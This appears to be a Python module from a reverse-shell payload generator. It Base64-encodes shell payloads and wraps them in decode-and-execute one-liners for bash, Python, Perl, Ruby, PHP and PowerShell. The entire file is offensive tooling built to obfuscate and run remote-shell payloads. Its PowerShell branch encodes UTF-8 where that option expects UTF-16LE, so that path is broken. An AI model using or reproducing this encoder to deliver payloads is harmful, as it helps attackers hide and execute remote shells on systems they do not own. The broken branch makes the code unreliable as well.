"""
Base64 encoder for reverse shell payloads.
Wraps raw payloads in context-appropriate decoder commands.
Author: Muhammad Shaban
"""
import base64


def encode(payload: str, shell_type: str = "bash") -> str:
    """Encode a payload in Base64 and wrap in a suitable decoder command.

    The decoder command varies by shell type to ensure the encoded payload
    can be decoded and executed in the correct language environment:

      - bash/sh:        echo <b64> | base64 -d | bash
      - python2/3:      python -c "import base64; exec(base64.b64decode(...))"
      - perl:           perl -e 'use MIME::Base64; eval(decode_base64(...))'
      - ruby:           ruby -e "require 'base64'; eval(Base64.decode64(...))"
      - php:            php -r "eval(base64_decode(...))"
      - powershell:     powershell -EncodedCommand <b64>

    Args:
        payload: The raw payload string to encode
        shell_type: The shell type key (e.g., 'bash', 'python3', 'perl')

    Returns:
        A Base64-encoded payload wrapped in its decoder command
    """
    b64_bytes = base64.b64encode(payload.encode())
    b64_str = b64_bytes.decode()

    shell_lower = shell_type.lower()

    if shell_lower in ("bash", "sh", "bash_tcp", "bash_readline", "bash_fd"):
        return f"echo {b64_str} | base64 -d | bash"
    elif shell_lower.startswith("python"):
        ver = shell_lower.replace("python", "")
        return (
            f"python{ver} -c \"import base64,sys;"
            f"exec(base64.b64decode('{b64_str}'))\""
        )
    elif shell_lower == "perl" or shell_lower.startswith("perl_"):
        return (
            f"perl -e 'use MIME::Base64;"
            f"eval(decode_base64(\"{b64_str}\"));'"
        )
    elif shell_lower.startswith("ruby"):
        return (
            f"ruby -e \"require 'base64';"
            f"eval(Base64.decode64('{b64_str}'))\""
        )
    elif shell_lower.startswith("php"):
        return (
            f"php -r \"eval(base64_decode('{b64_str}'));\""
        )
    elif shell_lower.startswith("powershell"):
        return f"powershell -EncodedCommand {b64_str}"
    else:
        # Default: assume bash-compatible shell
        return f"echo {b64_str} | base64 -d | bash"


def encode_bare(payload: str) -> str:
    """Encode payload to raw Base64 without any decoder wrapper.

    Useful when you want to handle the decoding yourself.

    Args:
        payload: The raw payload string

    Returns:
        Base64-encoded string
    """
    return base64.b64encode(payload.encode()).decode()